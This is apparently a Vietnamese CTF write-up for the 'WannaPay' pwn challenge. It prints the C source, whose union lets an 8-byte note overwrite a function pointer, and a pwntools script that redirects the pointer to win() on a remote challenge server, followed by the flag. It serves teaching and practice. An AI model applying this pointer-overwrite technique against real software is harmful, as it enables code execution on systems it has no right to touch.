---
title: ' WannaPay'
description: ''
date: '2026-12-13T14:12:43.584Z'
categories:
  - Writeup
writeup_group: CTF
writeup_subgroup: WANNAGAME FRESHMAN 2026
tags:
  - Pwn
  - Easy
cover: 'https://i.pinimg.com/736x/79/f8/12/79f81294cd18d71066a7132da0f7eece.jpg'
math: false
draft: false
author: Hân
---
#  WannaPay

## Challenge description
> hi chat

**Author:** ksan
## Solution
```C++
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <string.h>

typedef void (*task_fn)(void);

enum slot_kind { SLOT_EMPTY = 0, SLOT_NOTE = 1, SLOT_HANDLER = 2 };

struct wallet {
    long balance;
    int  state;
    union {
        char    note[8];
        task_fn handler;
    } slot;
};

static struct wallet w;

void win(void) {
    char buf[128];
    FILE *f = fopen("/flag.txt", "r");
    if (!f) {
        puts("[!] /flag.txt is missing on the server. Please contact an admin.");
        return;
    }
    memset(buf, 0, sizeof buf);
    fread(buf, 1, sizeof buf - 1, f);
    fclose(f);
    printf("%s", buf);
    fflush(stdout);
}

static void greet(void) {
    puts("[*] Task done. Thanks for banking with WannaPay!");
}

static int menu(void) {
    char line[32];
    puts("");
    puts("==== WannaPay :: Freshman Wallet ====");
    puts(" 1. Write note");
    puts(" 2. Run task handler");
    puts(" 3. Check balance");
    puts(" 0. Logout");
    printf("> ");
    fflush(stdout);
    if (!fgets(line, sizeof line, stdin)) exit(0);
    return atoi(line);
}

int main(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stdin,  NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);

    w.balance      = 1000;
    w.state        = SLOT_HANDLER;
    w.slot.handler = greet;

    puts("Internal e-wallet for freshmen.");
    puts("To save precious RAM, your note and your task handler share the");
    puts("same storage slot. Handle with care!");

    for (;;) {
        switch (menu()) {
        case 1:
            printf("Enter note (up to 8 bytes): ");
            fflush(stdout);
            read(0, w.slot.note, 8);
            w.state = SLOT_NOTE;
            puts("[*] Note saved.");
            break;
        case 2:
            puts("[*] Dispatching task handler...");
            w.slot.handler();
            break;
        case 3:
            printf("[*] Balance: %ld WannaCoin\n", w.balance);
            break;
        case 0:
            puts("Bye!");
            return 0;
        default:
            puts("[!] Unknown option.");
            break;
        }
    }
}
```
`union` cũng là kiểu dữ liệu mà người dùng tự định nghĩa tương tự như `struct`, nhưng nó cho phép nhiều thành viên có kiểu dữ liệu khác nhau chia sẻ chung một vùng nhớ. Vậy khi ta nhập `8 bytes` vào `note` thì giá trị ở `handler` cũng bị thay đổi theo.

Ban đầu ta nhập `1` để ghi hàm `win` vào `note`, sau đó nhập `2` để chạy `handler`, ở đây là hàm `win`. Sau đó lụm lúa thôi.
```Python
#!/usr/bin/env python3
from pwn import *
context.binary = exe = ELF('./chall')
context.log_level = "debug"
# p = process(exe.path)
p = remote("45.122.249.68", 10345)

win = 0x401296
p.sendline(b"1")
p.sendafter(b"Enter note (up to 8 bytes):", p64(win))
time.sleep(0.1)
p.sendline(b"2")
p.interactive()
```
![image](/images/post/2026/12/wannapay-1797172374033-5r2zg.png)
flag: `W1{un10n_sl0t_c0nfus10n_pwn3d_th3_w4ll3t}`
